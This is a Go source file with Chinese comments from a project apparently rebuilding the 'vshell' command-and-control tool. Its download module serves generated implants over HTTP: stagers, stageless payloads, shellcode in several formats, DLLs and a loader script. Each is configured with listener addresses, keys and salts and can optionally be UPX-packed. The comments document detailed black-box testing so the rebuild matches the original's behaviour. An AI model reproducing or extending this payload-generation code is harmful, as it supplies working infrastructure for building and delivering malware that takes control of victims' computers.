// Package download 客户端生成模块（对应原程序 DownloadController 的 6 个 action）。
//
// 每个 action 的入参（全部实测确认，大小写敏感）：
//
//	GET /api/download/stage?arch=&id=                loader（只支持 tcp/ws）
//	GET /api/download/stageless?arch=&id=&proxy=&upx=&vip=
//	GET /api/download/shellcode?arch=&id=            arch 带扩展名：.bin/.c/.raw.txt/.exe
//	GET /api/download/dll?arch=&id=&proxy=&upx=      arch 必须是 windows_amd64.dll / windows_i386.dll
//	GET /api/download/listen?host=&port=&tp=&vkey=&salt=&arch=&upx=&ebpf=
//	GET /api/download/listendll?host=&port=&tp=&vkey=&salt=&arch=&upx=
//
// listen / listendll 不依赖监听器记录，直接把 host/port/vkey/salt 写进载荷。
package download

import (
	"bytes"
	"net/http"
	"strconv"
	"time"

	"vshell/rebuild/internal/dl"
	"vshell/rebuild/internal/httpx"
	"vshell/rebuild/internal/store"
)

// Module 客户端生成。
type Module struct {
	st  *store.Store
	au  *httpx.Auth
	vip bool
}

// New 构造模块。vip 对应原版授权 vip 开关：oss 监听器的 stageless/dll 下载需 VIP。
func New(st *store.Store, au *httpx.Auth, vip bool) *Module {
	return &Module{st: st, au: au, vip: vip}
}

// Register 注册路由。
func (m *Module) Register(mux *http.ServeMux) {
	g := m.au.Guard
	for _, kind := range dl.Kinds {
		mux.HandleFunc("/api/download/"+kind, g(m.generate(kind)))
	}
	// /download/ebpf、/download/script、/download/diystage 只是前端页面路由，
	// 服务端没有对应 action（GET 会掉进静态处理器回 404 空 body）。
}

// Specs 供调试：asset 目录里有哪些模板。
func Specs() map[string][]string { return dl.Specs() }

func (m *Module) generate(kind string) http.HandlerFunc {
	return func(w http.ResponseWriter, r *http.Request) {
		q := r.URL.Query()
		req := dl.Req{
			Kind:  kind,
			Arch:  q.Get("arch"),
			Mode:  "",
			Proxy: q.Get("proxy"),
			UPX:   truthy(q.Get("upx")),
			Ebpf:  truthy(q.Get("ebpf")),
		}
		// 官方没有默认 arch：缺省时会拼出 "tcp_" 这种名字并报 file does not exist
		if (kind == "dll" || kind == "listendll") && req.Arch == "loader" {
			// "下载 Loader" 按钮：arch=loader 直接下发 script/dllLoader.go，不需要 id
			data, err := dl.LoadScript("dllLoader.go")
			if err != nil {
				httpx.Fail(w, err.Error())
				return
			}
			writeSmall(w, "dllLoader.go", data)
			return
		}

		switch kind {
		case "listen", "listendll":
			// 显式参数模式：只看 query，不查监听器记录（tp 为空时也不会补成 tcp）
			req.Host = q.Get("host")
			req.Port, _ = strconv.Atoi(q.Get("port"))
			req.Mode = q.Get("tp")
			req.Vkey = q.Get("vkey")
			req.Salt = q.Get("salt")
		default:
			// 监听器模式：从 id 取监听器
			// 第 129 轮实测：id 只判"解析后是不是 0"——`id=-1` 会去查库然后回
			// "not found"（62 字节），只有缺省/空/非数字/0 才是 "id is null"。
			id, err := strconv.Atoi(q.Get("id"))
			if err != nil || id == 0 {
				httpx.Fail(w, "id is null")
				return
			}
			l, err := m.st.Listener(id)
			if err != nil {
				httpx.Fail(w, "not found")
				return
			}
			if l.Mode == "oss" && (kind == "stageless" || kind == "dll") && !m.vip {
				httpx.Fail(w, "Not VIP License")
				return
			}
			req.Mode = l.Mode
			req.ConnectAddr = l.ConnectAddr
			if l.Mode == "oss" {
				req.ConnectAddr = l.OssUrl
			}
			req.DNSDomain = l.DNSDomain
			req.PublicDNS = l.PublicDNS
			req.Vkey = l.Vkey
			req.Salt = l.EncryptSalt
			req.DisconnectTimeout = l.DisconnectTimeout
			req.PingInterval = l.PingInterval
		}

		data, name, err := dl.Generate(req)
		if err != nil {
			httpx.Fail(w, err.Error())
			return
		}
		// 第 129 轮实测：
		//   - upx 只对 stageless / dll / listen / listendll 生效；stage / shellcode
		//     官方直接吐原始载荷（upx=1 体积不变）。
		//   - stage / shellcode 永远是"直写"响应（无 Accept-Ranges / 不支持 Range）；
		//     其余四个走 ServeContent（有 Accept-Ranges、Range 能 206）。
		if req.UPX && kind != "stage" && kind != "shellcode" {
			if packed, err := dl.Pack(data); err == nil {
				data = packed
			}
		}
		if kind == "stage" || kind == "shellcode" {
			writeSmall(w, name, data)
			return
		}
		writeFile(w, r, name, data)
	}
}

// truthy 复刻官方 upx/ebpf 的布尔口径（第 129 轮实测）：就是 strconv.ParseBool
// —— "1"/"t"/"T"/"true"/"TRUE"/"True" 为真，其余（yes/on/y/" 1"/01…）都是假。
func truthy(s string) bool {
	b, err := strconv.ParseBool(s)
	return err == nil && b
}

// setHeaders 是两种下发方式共用的响应头（顺序与原程序一致）。
func setHeaders(w http.ResponseWriter, name string, size int) {
	h := w.Header()
	h.Set("Content-Description", "File Transfer")
	h.Set("Content-Type", "application/octet-stream")
	h.Set("Content-Disposition", "attachment; filename="+name)
	h.Set("Content-Transfer-Encoding", "binary")
	h.Set("Expires", "0")
	h.Set("Cache-Control", "must-revalidate")
	h.Set("Pragma", "public")
	h.Set("Content-Length", strconv.Itoa(size))
}

// writeSmall 用于 stage / shellcode：直接写 body，不带 Accept-Ranges / Last-Modified。
func writeSmall(w http.ResponseWriter, name string, data []byte) {
	setHeaders(w, name, len(data))
	_, _ = w.Write(data)
}

// writeFile 用于 stageless / dll / listen / listendll：走 http.ServeContent，
// 会自动补上 Accept-Ranges、Last-Modified，并支持 Range 请求。
func writeFile(w http.ResponseWriter, r *http.Request, name string, data []byte) {
	setHeaders(w, name, len(data))
	http.ServeContent(w, r, name, time.Now(), bytes.NewReader(data))
}
